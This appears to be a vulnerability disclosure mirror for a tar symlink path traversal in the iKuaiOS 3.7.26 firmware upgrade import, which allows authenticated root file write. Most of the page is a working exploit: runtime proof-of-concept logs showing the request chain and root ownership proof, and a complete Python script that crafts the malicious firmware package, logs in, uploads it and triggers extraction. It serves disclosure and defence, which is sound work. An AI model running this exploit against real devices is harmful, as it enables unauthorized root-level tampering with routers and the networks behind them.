# iKuaiOS 3.7.26 — upgrade tar symlink path traversal, arbitrary file write (CAN-2026-2044058)

**MITRE CAN:** CAN-2026-2044058
**Evidence date:** 2026-12-10 (mirror)  
**Status:** CVE ID requested via MITRE CNA-LR; this page is the durable evidence mirror.  
**Contact:** waterhunter2000@gmail.com

## Description (as submitted to MITRE)

iKuaiOS 3.7.26: the upgrade tar import extracts archive members without symlink confinement; a symlink entry escapes the extraction root, giving authenticated-admin arbitrary file write. Runtime PoC against the official build. Vendor notified 2026-11-19.

---

## Runtime PoC evidence

```
iKuai 3.7.26 Build202609111743 — 升级包 tar symlink 穿越 → root 任意文件写
=====================================================================
采集：2026-11-19 07:59 CST（本地 QEMU 靶机 192.168.215.2:19080，admin/admin）

--- 基线 ---
GET /sl_764296.txt -> 404

--- 升级包（fw_tar_symlink.bin, USTAR tar.gz in body）---
tar entries:
  link                      SYMTYPE -> ../../../../usr/ikuai/www
  link/sl_764296.txt        file "SYMLINK-TRAVERSAL-WRITE\n"
  autoconf                  file "300070022 app.dat\n"
header JSON:
  {"firmwareid":"20001","md5":"<body md5>","sha256":"<body sha256[0:32]>","length":"<body len>","version":"3.7.26"}

--- 请求链 ---
POST /Action/call {"func_name":"upgrade","action":"clean_file","param":{}}      -> Success
POST /Action/upload (field=t5.bin)                                             -> Success
POST /Action/call {"func_name":"upgrade","action":"parse_file","param":{"filename":"t5.bin"}}
  -> {"Result":30000,"ErrMsg":"Success"}
POST /Action/call {"func_name":"upgrade","action":"update_file","param":{}}
  -> {"Result":30000,"ErrMsg":"Success"}

--- 结果 ---
GET /sl_764296.txt -> 200
  SYMLINK-TRAVERSAL-WRITE

--- 属主证明（用 finding01 的 JSON 注入执行命令读取）---
GET /owner_proof.txt ->
  uid=0(root) gid=0(root) groups=0(root)
  -rw-r--r--    1 root     root            24 Jan  1  1970 /usr/ikuai/www/sl_764296.txt
  root:root 644

--- 对照（负结果，证明是 symlink 而非 ../）---
普通 tar（条目名 "../../../../usr/ikuai/www/tar_pwn.txt" + autoconf）
update_file -> Success，GET /tar_pwn.txt -> 404（../ 被 busybox tar 剥离）
```

## PoC script

```
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
iKuai (iKuai8) 3.7.26 - authenticated root arbitrary file write
tar symlink traversal in __upgrade_dpi (update_file action)

Chain:
  login -> clean_file -> upload(firmware with tar.gz body) -> parse_file -> update_file
  tar extracts "link -> ../../../../usr/ikuai/www" then "link/<name>" through the symlink.

Stdlib only. Authorized testing only.
"""
import argparse, hashlib, io, json, struct, sys, tarfile, zlib, urllib.request, urllib.parse, http.cookiejar, ipaddress, random

def build(target_rel, content=b"SYMLINK-TRAVERSAL-WRITE\n"):
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz", format=tarfile.USTAR_FORMAT) as t:
        s = tarfile.TarInfo("link"); s.type = tarfile.SYMTYPE; s.linkname = "../../../../" + target_rel.rsplit("/",1)[0]
        t.addfile(s)
        ti = tarfile.TarInfo("link/" + target_rel.rsplit("/",1)[1]); ti.size = len(content)
        t.addfile(ti, io.BytesIO(content))
        ti2 = tarfile.TarInfo("autoconf"); d2 = b"300070022 app.dat\n"; ti2.size = len(d2)
        t.addfile(ti2, io.BytesIO(d2))
    body = buf.getvalue()
    obj = {"firmwareid":"20001","md5":hashlib.md5(body).hexdigest(),
           "sha256":hashlib.sha256(body).hexdigest()[:32],"length":str(len(body)),"version":"3.7.26"}
    j = json.dumps(obj, separators=(",",":")).encode()
    co = zlib.compressobj(9, zlib.DEFLATED, -15); raw = co.compress(j)+co.flush()
    hdr = raw + struct.pack("<II", zlib.crc32(j)&0xffffffff, len(j))
    return struct.pack(">I", len(hdr)) + hdr + body

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True)
    ap.add_argument("--user", default="admin"); ap.add_argument("--password", default="admin")
    ap.add_argument("--write", default="usr/ikuai/www/poc_marker.txt", help="path relative to / (must start with a dir)")
    ap.add_argument("--authorized", action="store_true")
    a = ap.parse_args()
    host = urllib.parse.urlparse(a.target).hostname or ""
    try:
        priv = ipaddress.ip_address(host).is_private or ipaddress.ip_address(host).is_loopback
    except ValueError:
        priv = host == "localhost"
    if not priv and not a.authorized:
        print("[!] public target; pass --authorized with written permission", file=sys.stderr); return 2
    fw = build(a.write); name = "upd_%s.bin" % random.randrange(16**6)
    jar = http.cookiejar.CookieJar(); op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
    def post(path, data, ctype):
        r = urllib.request.Request(a.target.rstrip("/")+path, data=data, method="POST")
        r.add_header("Content-Type", ctype)
        return op.open(r, timeout=20).read().decode("utf-8","replace")
    def call(fn, act, param):
        return post("/Action/call", json.dumps({"func_name":fn,"action":act,"param":param}).encode(), "application/json")
    print("[1]", post("/Action/login", json.dumps({"username":a.user,"passwd":hashlib.md5(a.password.encode()).hexdigest(),"remember":False}).encode(), "application/json").strip())
    print("[2]", call("upgrade","clean_file",{}).strip())
    b = "----ik"+str(random.randrange(10**12))
    mp = ("--%s\r\nContent-Disposition: form-data; name=\"%s\"; filename=\"%s\"\r\nContent-Type: application/octet-stream\r\n\r\n" % (b,name,name)).encode()+fw+("\r\n--%s--\r\n"%b).encode()
    print("[3]", post("/Action/upload", mp, "multipart/form-data; boundary="+b).strip())
    print("[4]", call("upgrade","parse_file",{"filename":name}).strip())
    print("[5]", call("upgrade","update_file",{}).strip())
    url = a.target.rstrip("/")+"/"+a.write.rsplit("/",1)[1]
    print("[6] verify:", url)
    return 0

if __name__ == "__main__":
    sys.exit(main())
```
